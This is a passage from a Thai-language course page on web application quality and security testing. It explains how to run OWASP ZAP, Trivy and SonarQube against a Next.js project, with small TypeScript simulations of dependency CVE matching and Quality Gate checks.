❌ Framing 'https://evil.example/' violates the following Content Security Policy directive: "default-src 'self'". The request has been blocked. Note that 'frame-src' was not explicitly set, so 'default-src' is used as a fallback.</pre>
</div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://nextjs.org/docs/app/guides/content-security-policy" target="_blank" rel="noopener">Next.js — Content Security Policy</a> · <a href="https://nextjs.org/docs/app/api-reference/config/next-config-js/headers" target="_blank" rel="noopener">next.config.js — headers</a> · <a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP" target="_blank" rel="noopener">MDN — Content Security Policy</a> · <a href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">OWASP — HTTP Security Response Headers Cheat Sheet</a></p>

                <!-- ===================== 8.7 ===================== -->
                <h4 class="topic-title" id="topic-8-7">เรื่องที่ 8.7: การติดตั้งและใช้งาน OWASP ZAP (Zed Attack Proxy)</h4>
                <p>
                    <strong>ZAP</strong> เป็นเครื่องมือ DAST แบบโอเพนซอร์สที่ได้รับความนิยมที่สุดตัวหนึ่ง เริ่มต้นภายใต้ OWASP (ปัจจุบันดูแลโดยทีม ZAP ร่วมกับ Checkmarx) ทำงานเป็น <strong>Proxy</strong> คั่นกลางระหว่างเบราว์เซอร์กับเว็บ จึงเห็นและแก้ไขทุกคำขอได้ และมีสแกนเนอร์อัตโนมัติ ขั้นตอนการทำงานแสดงในรูปที่ 8.4
                </p>
                <div class="ethics-box">⚖️ <strong>จริยธรรมและกฎหมาย:</strong> การสแกนช่องโหว่โดยเฉพาะ Active Scan คือการส่งข้อมูลโจมตีจริง ทำได้เฉพาะ <strong>ระบบของตนเองบนเครื่องของตนเอง</strong> หรือระบบที่เจ้าของอนุญาตเป็นลายลักษณ์อักษรเท่านั้น การสแกนเว็บของผู้อื่นแม้ "แค่ลองดู" อาจผิด พ.ร.บ.ว่าด้วยการกระทำความผิดเกี่ยวกับคอมพิวเตอร์ ทำให้ระบบของผู้อื่นล่ม และถูกบล็อกเครือข่ายของวิทยาลัย ในหน่วยนี้สแกนเฉพาะ <code>localhost</code> (ผ่าน host.docker.internal) เท่านั้น</div>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-zap.svg" alt="แผนภาพ ZAP ใน Docker สแกนเว็บของเราที่ host.docker.internal:3000 เป็น 3 ขั้น คือ Spider ไล่ตามลิงก์ Passive Scan อ่านคำตอบโดยไม่โจมตี และ Active Scan ส่งข้อมูลโจมตีจริงเฉพาะระบบที่ได้รับอนุญาต Baseline Scan ใช้ 2 ขั้นแรก ผลแต่ละกฎเป็น PASS WARN FAIL หรือ IGNORE และผลจริงก่อนแก้ WARN 10 หลังแก้ WARN 2" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.4:</strong> ขั้นตอนการทำงานของ ZAP ระดับผลของกฎ และผลจริงก่อนและหลังเพิ่ม Security Headers
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพประกอบจัดทำขึ้นสำหรับบทเรียนนี้</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="22%">วิธีติดตั้ง/ใช้งาน</th><th width="40%">คำสั่งหรือขั้นตอน</th><th>เหมาะกับ</th></tr>
                    <tr><td><strong>Docker (ใช้ในหน่วยนี้)</strong></td><td><code>docker pull ghcr.io/zaproxy/zaproxy:stable</code> แล้วรันสคริปต์สำเร็จรูป <code>zap-baseline.py</code>, <code>zap-full-scan.py</code> หรือ <code>zap-api-scan.py</code></td><td>สแกนอัตโนมัติ ได้ผลเหมือนกันทุกเครื่อง นำไปใส่ใน CI ได้</td></tr>
                    <tr><td><strong>ZAP Desktop</strong></td><td>ดาวน์โหลดตัวติดตั้ง Windows จาก zaproxy.org (มี Java ในตัว) → เปิดโปรแกรม → <strong>Automated Scan</strong> ใส่ URL → Attack หรือ <strong>Manual Explore</strong> เปิดเบราว์เซอร์ผ่าน Proxy แล้วใช้เว็บตามปกติ</td><td>เรียนรู้ ดูคำขอทีละรายการ ทดสอบหน้าที่ต้อง Login</td></tr>
                </table>
                <p>
                    สคริปต์ของ ZAP บน Docker เข้าถึงเว็บบนเครื่องเราผ่านชื่อ <code class="inline-code">host.docker.internal</code> (localhost ภายในคอนเทนเนอร์คือตัวคอนเทนเนอร์เอง) และเขียนรายงานลงโฟลเดอร์ <code class="inline-code">/zap/wrk</code> ที่ต้อง Mount จากเครื่องเรา ตัวเลือกสำคัญ: <code class="inline-code">-t</code> URL เป้าหมาย, <code class="inline-code">-r</code> รายงาน HTML, <code class="inline-code">-J</code> รายงาน JSON, <code class="inline-code">-c</code> ไฟล์กำหนดระดับของกฎ และ <code class="inline-code">-I</code> ไม่คืน Exit Code ผิดพลาดเมื่อมีแค่ WARN รายงานแต่ละรายการบอก <strong>Risk</strong> (ความรุนแรง) คู่กับ <strong>Confidence</strong> (ความมั่นใจว่าไม่ใช่ผลบวกลวง) เช่น "Medium (High)" พร้อม URL หลักฐาน (Evidence) รหัส CWE และวิธีแก้
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 700px;">
                            <img src="img/unit8-zap-before.png" alt="ภาพหน้าจอรายงาน ZAP Scanning Report ของ http://host.docker.internal:3000 ZAP เวอร์ชัน 2.17.1 สรุป High 0, Medium 3, Low 6, Informational 5 รายการแจ้งเตือนได้แก่ Absence of Anti-CSRF Tokens, CSP Header Not Set, Missing Anti-clickjacking Header, Cross-Origin headers, Permissions Policy, X-Powered-By และ X-Content-Type-Options" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.5:</strong> รายงาน HTML ของ ZAP Baseline Scan กับเว็บ Next.js ก่อนแก้ไข (Medium 3, Low 6, Informational 5)
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p>
                    <strong>ไม่ใช่ทุกคำเตือนคือปัญหาจริง</strong> ตัวอย่างจากรายงานนี้: "Absence of Anti-CSRF Tokens" แจ้งว่าฟอร์ม Login ไม่มี Token กัน CSRF แต่ฟอร์มนี้เรียก Server Action ซึ่ง Next.js ตรวจ Header Origin ให้ทุกครั้ง และ Cookie เป็น SameSite=Lax (หน่วยที่ 7) จึงเป็น <strong>ผลบวกลวง (False Positive)</strong> สำหรับระบบนี้ ส่วน "Cross-Origin-Embedder-Policy" จำเป็นเฉพาะเว็บที่ใช้ความสามารถพิเศษบางอย่าง และถ้าเปิดโดยไม่จำเป็นอาจทำให้โหลดรูปหรือฟอนต์จากที่อื่นไม่ได้ เมื่อตรวจแล้วให้บันทึกการตัดสินใจลงไฟล์ <code class="inline-code">.zap/rules.tsv</code> พร้อมเหตุผล ทีมจะเห็นว่าคำเตือนใดถูกพิจารณาแล้ว:
                </p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">.zap/rules.tsv (คั่นด้วย Tab)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre># รายการกฎของ ZAP ที่ตรวจแล้วว่าไม่ใช่ปัญหาจริงของโปรเจกต์นี้ (รูปแบบ: รหัสกฎ&lt;TAB&gt;IGNORE|WARN|FAIL&lt;TAB&gt;เหตุผล)
10202	IGNORE	(Server Actions ตรวจ Origin เอง และ Cookie เป็น SameSite=Lax)
10049	IGNORE	(ข้อมูลประกอบเรื่อง Cache ไม่ใช่ช่องโหว่)
10111	IGNORE	(แจ้งว่าพบหน้า Login เท่านั้น)
10031	IGNORE	(ค่า $ACTION_ เป็น ID ของ Server Action ที่ React สร้าง ไม่ได้มาจากผู้ใช้)
10038	FAIL	(ต้องมี CSP เสมอ)
10020	FAIL	(ต้องป้องกัน Clickjacking เสมอ)</pre>
</div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://www.zaproxy.org/getting-started/" target="_blank" rel="noopener">ZAP — Getting Started</a> · <a href="https://www.zaproxy.org/docs/docker/baseline-scan/" target="_blank" rel="noopener">ZAP — Baseline Scan</a> · <a href="https://www.zaproxy.org/docs/alerts/" target="_blank" rel="noopener">ZAP — Alert Details (รายละเอียดของแต่ละกฎ)</a> · <a href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">OWASP Top 10</a></p>

                <!-- ===================== 8.8 ===================== -->
                <h4 class="topic-title" id="topic-8-8">เรื่องที่ 8.8: การติดตั้งและใช้งาน Trivy (Vulnerability Scanner)</h4>
                <p>
                    <strong>Trivy</strong> เป็นเครื่องมือโอเพนซอร์สของ Aqua Security ที่สแกนได้หลายเป้าหมายด้วยโปรแกรมเดียว: ไลบรารีจาก lockfile (<code class="inline-code">package-lock.json</code>), ระบบปฏิบัติการและแพ็กเกจใน <strong>Docker Image</strong>, ความลับที่หลุดอยู่ในโค้ด (Secret เช่น API Key) และการตั้งค่าที่ไม่ปลอดภัย (Misconfiguration เช่น Dockerfile ที่รันด้วย root) ข้อมูลช่องโหว่มาจากฐานข้อมูลที่ Trivy ดาวน์โหลดและอัปเดตเอง (ครั้งแรกประมาณ 150 MB) คำศัพท์ที่ต้องรู้:
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="24%">คำศัพท์</th><th>ความหมาย</th></tr>
                    <tr><td><strong>CVE</strong> (Common Vulnerabilities and Exposures)</td><td>รหัสสากลของช่องโหว่ที่ประกาศแล้ว เช่น CVE-2022-23539 ทุกเครื่องมือใช้รหัสเดียวกัน ค้นรายละเอียดต่อได้</td></tr>
                    <tr><td><strong>Severity</strong></td><td>ระดับความรุนแรงจากคะแนน CVSS 0–10: CRITICAL (9.0 ขึ้นไป), HIGH (7.0–8.9), MEDIUM (4.0–6.9), LOW (ต่ำกว่า 4.0)</td></tr>
                    <tr><td><strong>Installed / Fixed Version</strong></td><td>เวอร์ชันที่ติดตั้งอยู่ และเวอร์ชันแรกที่แก้แล้ว วิธีแก้ส่วนใหญ่คืออัปเดตเป็น Fixed Version ขึ้นไป</td></tr>
                    <tr><td><strong>Status: fixed / affected</strong></td><td>fixed = มีเวอร์ชันที่แก้แล้ว, affected = ยังไม่มีวิธีแก้ (ตัวเลือก <code>--ignore-unfixed</code> ซ่อนกลุ่มนี้)</td></tr>
                    <tr><td><strong>Direct / Transitive</strong></td><td>ไลบรารีที่เราติดตั้งเอง / ไลบรารีที่ไลบรารีอื่นดึงมา (ใน node_modules ส่วนใหญ่เป็นแบบหลัง)</td></tr>
                </table>
                <p>
                    การติดตั้ง: ใช้ Docker (<code class="inline-code">docker pull aquasec/trivy</code>) เหมือนเครื่องมืออื่นในหน่วยนี้ หรือดาวน์โหลดไฟล์โปรแกรมสำหรับ Windows จากหน้า Releases ของ aquasecurity/trivy บน GitHub คำสั่งย่อยหลัก: <code class="inline-code">trivy fs</code> สแกนโฟลเดอร์, <code class="inline-code">trivy image</code> สแกน Docker Image, <code class="inline-code">trivy config</code> สแกนไฟล์ตั้งค่า ตัวเลือกที่ใช้บ่อย: <code class="inline-code">--scanners vuln,secret,misconfig</code>, <code class="inline-code">--severity HIGH,CRITICAL</code>, <code class="inline-code">--ignore-unfixed</code>, <code class="inline-code">--skip-dirs</code> และ <code class="inline-code">--exit-code 1</code> (คืนค่า 1 เมื่อพบ ใช้หยุด CI) ตัวอย่างต่อไปนี้จำลองหลักการของ SCA: อ่านรายการแพ็กเกจจาก lockfile แล้วเทียบเวอร์ชันกับฐานข้อมูลช่องโหว่ (ข้อมูล CVE ของ jsonwebtoken เป็นข้อมูลจริงที่ Trivy รายงานในปฏิบัติการ):
                </p>
<div class="code-window" data-run-ts>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>type Severity = "LOW" | "MEDIUM" | "HIGH" | "CRITICAL";
interface Advisory { pkg: string; cve: string; severity: Severity; fixed: string; title: string }

// ฐานข้อมูลช่องโหว่แบบย่อ: เวอร์ชันที่ "ต่ำกว่า fixed" ถือว่ามีช่องโหว่
const db: Advisory[] = [
  { pkg: "jsonwebtoken", cve: "CVE-2022-23539", severity: "HIGH", fixed: "9.0.0", title: "Unrestricted key type could lead to legacy keys usage" },
  { pkg: "jsonwebtoken", cve: "CVE-2022-23540", severity: "MEDIUM", fixed: "9.0.0", title: "Insecure default algorithm in jwt.verify()" },
  { pkg: "jsonwebtoken", cve: "CVE-2022-23541", severity: "MEDIUM", fixed: "9.0.0", title: "Insecure implementation of key retrieval function" },
  // ❌ { pkg: "express", cve: "CVE-0000-0000", severity: "SEVERE", fixed: "1.0.0", title: "ทดลอง" },
];

// เทียบเวอร์ชันแบบ Semantic Versioning: MAJOR.MINOR.PATCH ทีละส่วนเป็นตัวเลข (ไม่ใช่เทียบข้อความ)
function compare(a: string, b: string): number {
  const pa = a.split(".").map(Number);
  const pb = b.split(".").map(Number);
  for (let i = 0; i &lt; 3; i++) if (pa[i] !== pb[i]) return pa[i] - pb[i];
  return 0;
}

// ส่วนหนึ่งของ package-lock.json (packages ที่ติดตั้งจริง)
const lockfiles: Record&lt;string, Record&lt;string, string&gt;&gt; = {
  "score-api (ปัจจุบัน)": { express: "5.3.0", jsonwebtoken: "9.0.3", pg: "8.23.1", bcryptjs: "3.0.3" },
  "ทดลองติดตั้ง jsonwebtoken@8.5.1": { express: "5.3.0", jsonwebtoken: "8.5.1", pg: "8.23.1", bcryptjs: "3.0.3" },
};

for (const [name, packages] of Object.entries(lockfiles)) {
  const found = db.filter((adv) =&gt; packages[adv.pkg] &amp;&amp; compare(packages[adv.pkg], adv.fixed) &lt; 0);
  console.log(`== ${name}: Total ${found.length}`);
  for (const f of found) console.log(`  ${f.pkg}@${packages[f.pkg]}  ${f.cve}  ${f.severity.padEnd(6)} แก้ใน ${f.fixed}  ${f.title}`);
}
console.log("\nเทียบเป็นข้อความ \"10.0.0\" &lt; \"9.0.0\" :", "10.0.0" &lt; "9.0.0", "← ผิด!");
console.log("เทียบเป็นตัวเลข compare(\"10.0.0\", \"9.0.0\") :", compare("10.0.0", "9.0.0"), "← มากกว่า 0 ถูกต้อง");</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) สังเกตว่า score-api ปัจจุบันไม่พบช่องโหว่ เพราะ jsonwebtoken 9.0.3 สูงกว่า 9.0.0 แล้ว (2) เปลี่ยน jsonwebtoken ของรายการแรกเป็น <code class="inline-code">"8.5.1"</code> แล้วรันใหม่ (3) ลบ <code class="inline-code">//</code> หน้าบรรทัด ❌ จะพบ <code class="inline-code">Type '"SEVERE"' is not assignable to type 'Severity'.</code> (4) ดูบรรทัดสุดท้าย: ทำไมการเทียบเวอร์ชันเป็นข้อความจึงอันตราย</div>
                <p>
                    ผลจริงในปฏิบัติการที่ควรจดจำ: Docker Image <code class="inline-code">node:22-alpine</code> ที่ดาวน์โหลดไว้นานแล้ว (สร้างเมื่อ 23 ก.ย.) มีช่องโหว่ระดับ HIGH ที่มีวิธีแก้แล้ว 10 รายการใน busybox, openssl, musl และ zlib แต่เมื่อสั่ง <code class="inline-code">docker pull node:22-alpine</code> ได้ Image ใหม่ (สร้างเมื่อ 9 ธ.ค.) เหลือ 0 รายการ <strong>Image บนเครื่องไม่อัปเดตตัวเอง</strong> ต้อง pull ใหม่เป็นประจำ ส่วน <code class="inline-code">postgres:18</code> ที่ใช้ Debian พบ 135 รายการ (HIGH 134, CRITICAL 1) ซึ่งมีทั้งรายการที่ยังไม่มีวิธีแก้ (affected) รายการที่ผู้ดูแล Debian เลื่อนการแก้ (fix_deferred) และหลายรายการอยู่ในเครื่องมือของระบบ เช่น util-linux ไม่ใช่ตัว PostgreSQL ตัวอย่างนี้แสดงว่าตัวเลขรวมอย่างเดียวไม่พอ ต้องดูสถานะและบริบทประกอบ แล้วบันทึกการยอมรับความเสี่ยงไว้ในไฟล์ <code class="inline-code">.trivyignore</code> (ใส่รหัส CVE ทีละบรรทัดพร้อมเหตุผลในคอมเมนต์)
                </p>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://trivy.dev/latest/getting-started/" target="_blank" rel="noopener">Trivy — Getting Started</a> · <a href="https://trivy.dev/latest/docs/target/filesystem/" target="_blank" rel="noopener">Trivy — Filesystem</a> · <a href="https://trivy.dev/latest/docs/target/container_image/" target="_blank" rel="noopener">Container Image</a> · <a href="https://www.cve.org/About/Overview" target="_blank" rel="noopener">CVE Program — Overview</a> · <a href="https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/" target="_blank" rel="noopener">OWASP — Vulnerable and Outdated Components</a></p>

                <!-- ===================== 8.9 ===================== -->
                <h4 class="topic-title" id="topic-8-9">เรื่องที่ 8.9: การติดตั้งและใช้งาน SonarQube Community Edition และ Quality Pipeline</h4>
                <p>
                    <strong>SonarQube</strong> ของ SonarSource เป็นเครื่องมือ SAST และตรวจคุณภาพโค้ดที่ใช้แพร่หลายในองค์กร รุ่นฟรีชื่อเดิมคือ Community Edition ปัจจุบันเรียกว่า <strong>SonarQube Community Build</strong> (Docker Image <code class="inline-code">sonarqube:community</code>) ประกอบด้วย 2 ส่วน: <strong>เซิร์ฟเวอร์</strong> (หน้าเว็บที่พอร์ต 9000 เก็บผลและประวัติ) และ <strong>Scanner</strong> (โปรแกรมที่อ่านซอร์สโค้ดบนเครื่องเรา วิเคราะห์ แล้วส่งผลขึ้นเซิร์ฟเวอร์ด้วย Token) ผลการวิเคราะห์แบ่งตาม <strong>คุณภาพของซอฟต์แวร์ 3 ด้าน</strong>:
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="20%">ด้าน</th><th width="40%">ความหมาย</th><th>ตัวอย่าง</th></tr>
                    <tr><td><strong>Security</strong></td><td>โค้ดที่อาจถูกโจมตีได้ และ Security Hotspot (โค้ดที่ต้องให้คนตรวจ)</td><td>ใช้ <code>Math.random()</code> สร้าง Token, เก็บรหัสผ่านไว้ในโค้ด</td></tr>
                    <tr><td><strong>Reliability</strong></td><td>โค้ดที่อาจทำงานผิดพลาด (บั๊ก)</td><td>Promise ที่ไม่ได้ await หรือ catch (พบในปฏิบัติการ)</td></tr>
                    <tr><td><strong>Maintainability</strong></td><td>โค้ดที่อ่านยากหรือแก้ยาก (Code Smell)</td><td>ฟังก์ชันซับซ้อนเกินไป, ตัวแปรที่ไม่ได้ใช้, โค้ดซ้ำ</td></tr>
                </table>
                <p>
                    <strong>Quality Gate</strong> คือชุดเงื่อนไขที่ตัดสินว่าโค้ด "ผ่าน" หรือ "ไม่ผ่าน" ค่าเริ่มต้นชื่อ <strong>Sonar way</strong> ตรวจเฉพาะ <strong>โค้ดใหม่ (New Code)</strong> ด้วยแนวคิด <strong>Clean as You Code</strong>: ไม่บังคับให้แก้โค้ดเก่าทั้งหมดในวันเดียว แต่โค้ดที่เพิ่มหรือแก้ต้องสะอาด เงื่อนไขคือ ไม่มี Issue ใหม่, Security Hotspot ถูกตรวจครบ, Coverage ของโค้ดใหม่อย่างน้อย 80% และโค้ดซ้ำไม่เกิน 3% โดยค่าเริ่มต้นจะ <strong>ไม่ตรวจ Coverage และโค้ดซ้ำถ้าโค้ดใหม่มีน้อยกว่า 20 บรรทัด</strong> (Ignore duplication and coverage on small changes) ข้อจำกัดของรุ่น Community ที่ควรรู้: วิเคราะห์ได้ Branch เดียว (main) ไม่มีการแสดงผลใน Pull Request และ <strong>ไม่ตรวจช่องโหว่ประเภท Injection (SQL Injection, XSS) แบบติดตามข้อมูลข้ามไฟล์</strong> ซึ่งหน้าเว็บของ SonarQube ก็แจ้งไว้เอง จึงยังต้องใช้ ZAP และการเขียนโค้ดอย่างระมัดระวังร่วมด้วย
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-sonar-issue.png" alt="ภาพหน้าจอ SonarQube หน้า Issues ของ hooks/useStudents.ts กฎ typescript:S9383 ข้อความ Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the void operator ด้าน Reliability ระดับ Medium สถานะ Closed (Fixed) หลังแก้แล้ว" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.6:</strong> Issue ด้าน Reliability ที่ SonarQube พบใน hooks/useStudents.ts (กฎ typescript:S9383) แสดงสถานะ Closed (Fixed) หลังแก้ในปฏิบัติการ
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p>ตัวอย่างนี้จำลองการตัดสิน Quality Gate แบบ Sonar way ด้วยตัวเลขจริงจาก 3 ครั้งของการสแกนในปฏิบัติการ:</p>
<div class="code-window" data-run-ts>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>interface NewCodeMetrics {
  label: string;
  newIssues: number;
  hotspotsReviewed: number; // เปอร์เซ็นต์
  linesToCover: number; // จำนวนบรรทัดใหม่ที่ควรมีเทสต์
  uncoveredLines: number;
  duplicatedPercent: number;
}

function qualityGate(m: NewCodeMetrics, ignoreSmallChanges = true) {
  const failed: string[] = [];
  if (m.newIssues &gt; 0) failed.push(`${m.newIssues} New issues (ต้องเป็น 0)`);
  if (m.hotspotsReviewed &lt; 100) failed.push(`Security Hotspots Reviewed ${m.hotspotsReviewed}% (ต้องเป็น 100%)`);
  const small = ignoreSmallChanges &amp;&amp; m.linesToCover &lt; 20;
  const coverage = m.linesToCover === 0 ? 100 : ((m.linesToCover - m.uncoveredLines) / m.linesToCover) * 100;
  if (!small &amp;&amp; coverage &lt; 80) failed.push(`${coverage.toFixed(1)}% Coverage (ต้องอย่างน้อย 80.0%)`);
  if (!small &amp;&amp; m.duplicatedPercent &gt; 3) failed.push(`${m.duplicatedPercent}% Duplication (ต้องไม่เกิน 3.0%)`);
  console.log(`${failed.length === 0 ? "✅ Passed" : "❌ Failed"}  ${m.label}${small ? "  (โค้ดใหม่น้อยกว่า 20 บรรทัด: ข้ามเงื่อนไข Coverage)" : ""}`);
  for (const f of failed) console.log("     -", f);
}

const scan2 = { label: "สแกนครั้งที่ 2: แก้ Promise แล้ว", newIssues: 0, hotspotsReviewed: 100, linesToCover: 1, uncoveredLines: 1, duplicatedPercent: 0 };
// (สแกนครั้งที่ 4 คือครั้งที่ 3 ซ้ำหลังปิดการข้าม ได้ผลตามรูปที่ 8.9)
const scan3 = { label: "สแกนครั้งที่ 3: เพิ่ม lib/ranking.ts ไม่มีเทสต์", newIssues: 0, hotspotsReviewed: 100, linesToCover: 12, uncoveredLines: 12, duplicatedPercent: 0 };
const scan5 = { label: "สแกนครั้งที่ 5: เพิ่ม tests/unit/ranking.test.ts", newIssues: 0, hotspotsReviewed: 100, linesToCover: 12, uncoveredLines: 2, duplicatedPercent: 0 };

console.log("== ค่าเริ่มต้น (ignoreSmallChanges = true)");
for (const s of [scan2, scan3]) qualityGate(s);
console.log("\n== ปิดการข้ามโค้ดน้อย (ตั้งค่าในปฏิบัติการขั้นตอนที่ 8.5 ก่อนสแกนครั้งที่ 4 และ 5)");
for (const s of [scan3, scan5]) qualityGate(s, false);</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) สังเกตว่าครั้งที่ 3 ผ่านในค่าเริ่มต้น เพราะโค้ดใหม่มีเพียง 12 บรรทัด แต่ไม่ผ่านเมื่อปิดการข้าม (ตรงกับรูปที่ 8.9 ในปฏิบัติการ) (2) ครั้งที่ 5 ได้ 83.3% เพราะยังมี 2 บรรทัดใหม่ใน page.tsx ที่ไม่มีเทสต์ (3) ลองตั้ง <code class="inline-code">newIssues: 1</code> ให้ครั้งที่ 5 แล้วดูว่าแม้ Coverage ผ่านก็ยังไม่ผ่าน Gate</div>
                <p>
                    <strong>Quality Pipeline</strong> นำทุกเครื่องมือในหน่วยนี้มาเรียงเป็นด่านตามรูปที่ 8.7 ด่านแรก ๆ เร็วและรันบ่อย ด่านหลังช้ากว่าและรันก่อนนำขึ้นระบบ ทุกเครื่องมือคืน <strong>Exit Code</strong> ที่ไม่ใช่ 0 เมื่อไม่ผ่าน จึงต่อกันเป็นระบบอัตโนมัติได้ แนวคิด <strong>Shift Left</strong> คือการย้ายการตรวจให้เร็วที่สุด (ไปทางซ้ายของเส้นเวลา) เพราะยิ่งพบช้า ยิ่งแก้ยากและเสียหายมาก
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-pipeline.svg" alt="แผนภาพ Quality Pipeline 5 ด่าน คือ tsc และ lint, Vitest พร้อม Coverage, SonarQube Quality Gate, Build และ Trivy, และ OWASP ZAP Baseline Scan บน staging พร้อม Exit Code ของแต่ละเครื่องมือ เช่น Gate ไม่ผ่านคืน 3 และ ZAP มี WARN คืน 2" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.7:</strong> Quality Pipeline: ลำดับการตรวจก่อนนำโค้ดขึ้นระบบจริง และ Exit Code ที่ใช้หยุด Pipeline (ค่าจริงจากปฏิบัติการ)
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพประกอบจัดทำขึ้นสำหรับบทเรียนนี้</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://docs.sonarsource.com/sonarqube-community-build/try-out-sonarqube/" target="_blank" rel="noopener">SonarQube Community Build — Try out SonarQube</a> · <a href="https://docs.sonarsource.com/sonarqube-community-build/analyzing-source-code/scanners/sonarscanner/" target="_blank" rel="noopener">SonarScanner CLI</a> · <a href="https://docs.sonarsource.com/sonarqube-community-build/quality-standards-administration/managing-quality-gates/introduction-to-quality-gates/" target="_blank" rel="noopener">Quality Gates</a> · <a href="https://docs.sonarsource.com/sonarqube-community-build/analyzing-source-code/test-coverage/javascript-typescript-test-coverage/" target="_blank" rel="noopener">JavaScript/TypeScript Test Coverage</a></p>
            </section>

            <hr style="margin: 40px 0; border: 0; border-top: 1px dashed #cbd5e1;">

            <section class="lesson-section" id="workshop">
                <h3>🛠️ 4. ตัวอย่างการปฏิบัติการทีละขั้นตอน (Step-by-Step Walkthrough)</h3>
                <p>
                    ปฏิบัติการนี้นำโปรเจกต์ <code class="inline-code">first-nextjs-app</code> และ Score API จากหน่วยที่ 6–7 มาผ่านกระบวนการตรวจสอบครบทุกด่านในรูปที่ 8.7 แบ่งเป็น 3 ช่วง
                    <strong>ช่วงที่ 1 (ขั้นตอนที่ 1–3)</strong> ติดตั้ง Vitest เขียน Unit Test, Component Test และทดสอบ Route Handler พร้อมวัด Coverage
                    <strong>ช่วงที่ 2 (ขั้นตอนที่ 4)</strong> วัดประสิทธิภาพด้วย Lighthouse และ PerformanceObserver แล้วแก้ปัญหา CLS
                    <strong>ช่วงที่ 3 (ขั้นตอนที่ 5–9)</strong> สแกนด้วย OWASP ZAP, Trivy และ SonarQube แก้ไขสิ่งที่พบ แล้วสแกนซ้ำยืนยันผล
                    ทุกตัวเลขในตารางด้านล่างได้จากการทำปฏิบัติการนี้จริง:
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="28%">สิ่งที่วัด</th><th width="18%">ก่อน</th><th width="18%">หลัง</th><th>สิ่งที่แก้</th></tr>
                    <tr><td>จำนวนเทสต์อัตโนมัติ</td><td>0</td><td>34 (ผ่านทั้งหมด)</td><td>Unit, Component และ Route Handler Test</td></tr>
                    <tr><td>CLS ของหน้า /students</td><td>0.179 ⚠️</td><td>0.061 ✅</td><td>จองพื้นที่ให้ fallback และสถานะกำลังโหลด</td></tr>
                    <tr><td>ZAP: คำเตือนของเว็บ Next.js</td><td>WARN 10</td><td>WARN 2, IGNORE 4</td><td>Security Headers + CSP, บันทึก False Positive</td></tr>
                    <tr><td>ZAP: คำเตือนของ Score API</td><td>WARN 3</td><td>WARN 1</td><td>ซ่อน X-Powered-By, เพิ่ม nosniff</td></tr>
                    <tr><td>Trivy: HIGH ใน node:22-alpine</td><td>10</td><td>0</td><td><code>docker pull</code> Image ใหม่</td></tr>
                    <tr><td>SonarQube: Issue / Quality Gate</td><td>1 / Failed</td><td>0 / Passed</td><td>แก้ Promise, เขียนเทสต์ให้โค้ดใหม่</td></tr>
                </table>
                <p>ไฟล์ที่สร้างใหม่และแก้ไขในหน่วยนี้:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">โครงสร้างไฟล์</span>
